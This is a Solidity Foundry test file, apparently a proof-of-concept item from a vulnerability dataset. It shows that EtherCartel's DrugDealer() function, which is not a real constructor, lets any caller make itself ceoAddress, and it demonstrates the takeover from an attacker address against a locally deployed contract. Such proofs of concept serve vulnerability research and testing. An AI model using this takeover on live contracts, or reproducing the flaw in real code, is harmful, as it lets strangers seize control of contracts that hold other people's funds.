// SPDX-License-Identifier: MIT
// sample_id: ac_cve_extra/ethereum@0x8c069c70e265a36738753e1707a8999111f655db
// Bug: DrugDealer() is not the constructor of EtherCartel, so anyone can call it and set ceoAddress = msg.sender.
// Test: attacker calls DrugDealer(); ceoAddress becomes the attacker.
// Written by researchx-executor (no external LLM worker).
pragma solidity ^0.8.13;
import "forge-std/Test.sol";
contract EtherCartel_poc is Test {
    address deployer = address(0xD0D0);
    address attacker = address(0xBAD);
    address victim = address(0xBEEF);
    address t;
    function _call(address who, bytes memory data) internal returns (bool ok, bytes memory ret) {
        vm.prank(who); (ok, ret) = t.call(data);
    }
    function _callv(address who, uint256 val, bytes memory data) internal returns (bool ok, bytes memory ret) {
        vm.prank(who); (ok, ret) = t.call{value: val}(data);
    }
    function _u(bytes memory data) internal view returns (uint256) {
        (bool ok, bytes memory r) = t.staticcall(data); require(ok); return abi.decode(r, (uint256));
    }
    function _a(bytes memory data) internal view returns (address) {
        (bool ok, bytes memory r) = t.staticcall(data); require(ok); return abi.decode(r, (address));
    }
    function setUp() public {
        vm.deal(deployer, 100 ether); vm.deal(victim, 100 ether); vm.deal(attacker, 1 ether);
        vm.prank(deployer);
        t = deployCode("EtherCartel.sol:EtherCartel");

    }
    function test_DrugDealer_attackerBecomesCeo() public {
        // no matching-name constructor ran, so ceo starts at address(0)
        assertEq(_a(abi.encodeWithSignature("ceoAddress()")), address(0));
        (bool ok,) = _call(attacker, abi.encodeWithSignature("DrugDealer()"));
        assertTrue(ok);
        assertEq(_a(abi.encodeWithSignature("ceoAddress()")), attacker);
    }
}
